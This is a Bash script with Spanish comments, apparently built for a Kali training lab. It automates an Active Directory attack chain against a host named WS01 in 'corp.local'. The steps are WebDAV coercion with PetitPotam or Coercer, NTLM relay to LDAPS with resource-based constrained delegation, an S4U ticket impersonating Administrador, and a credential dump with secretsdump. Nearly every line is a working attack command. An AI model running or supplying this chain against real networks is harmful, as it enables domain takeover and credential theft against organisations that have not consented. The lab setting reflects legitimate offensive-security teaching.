#!/usr/bin/env bash
# run-attack.sh  (Kali) -- WebClient: coercion por HTTP -> LDAPS -> RBCD -> S4U.
# Uso: ./run-attack.sh <tu_nombre>1 '<pass>' <IP_WS01> <IP_KALI>
U="${1:?usuario}"; P="${2:?contrasena}"; WS01="${3:?IP de WS01}"; KALI="${4:?IP de Kali}"; DC=10.0.2.5
KX="${KRBRELAYX:-$HOME/krbrelayx}"; PP="${PETITPOTAM:-$HOME/PetitPotam}"
# --- comun a los scripts de Kali: ensena cada comando y pide Intro antes de ejecutarlo ---
paso() {  # paso <letra> <que hace> <comando>
  echo; echo "[$1] $2"; echo "    \$ $3"
  read -rp "    Intro para ejecutarlo, s para saltarlo, Ctrl+C para salir: " r
  [ "$r" = "s" ] || eval "$3"
}
otra_terminal() {  # otra_terminal <letra> <que hace> <comando>
  echo; echo "[$1] $2"; echo "    En OTRA terminal, y dejalo corriendo:"; echo "    \$ $3"
  read -rp "    Intro cuando este escuchando: " _
}
paso B "WebClient arrancado en WS01?" "nxc smb $WS01 -u '$U' -p '$P' -M webdav"
paso C "Registro DNS 'kali' -> $KALI en el DNS de AD (cualquier usuario puede crearlo)" \
  "python3 $KX/dnstool.py -u 'corp.local\\$U' -p '$P' -r kali.corp.local -a add -d $KALI $DC"
echo "    Espera unos minutos a que el DNS lo cargue: nslookup kali.corp.local $DC"
otra_terminal D "ntlmrelayx a LDAPS: crea un equipo y le da RBCD sobre quien llegue" \
  "impacket-ntlmrelayx -t ldaps://$DC --delegate-access -smb2support"
paso E1 "Coercion por HTTP: la ruta kali@80/x hace que WS01 use WebDAV (PetitPotam, MS-EFSR)" \
  "python3 $PP/PetitPotam.py -u '$U' -p '$P' -d corp.local kali@80/x $WS01"
echo "    Si no llega nada a ntlmrelayx, prueba con Coercer:"
paso E2 "Coercer por HTTP" \
  "coercer coerce -u '$U' -p '$P' -d corp.local -t $WS01 -l kali --auth-type http --http-port 80 --always-continue"
echo "    En ntlmrelayx: 'Adding new computer ... XXXXXXXX\$' y 'can now impersonate users on WS01\$'"
read -rp "    Equipo creado (con \$): " EQ; read -rp "    Su contrasena: " EQP
paso F "S4U: ticket cifs/ws01 'como Administrador' con el equipo creado" \
  "impacket-getST -spn cifs/ws01.corp.local -impersonate Administrador -dc-ip $DC 'corp.local/$EQ:$EQP'"
paso G "Volcar las credenciales de WS01 (ws01.corp.local debe resolver: DNS del DC o /etc/hosts)" \
  "export KRB5CCNAME='Administrador@cifs_ws01.corp.local@CORP.LOCAL.ccache'; impacket-secretsdump -k -no-pass ws01.corp.local"
echo; echo "[R] En el DC: cleanup.ps1 -Equipo ${EQ%\$}"
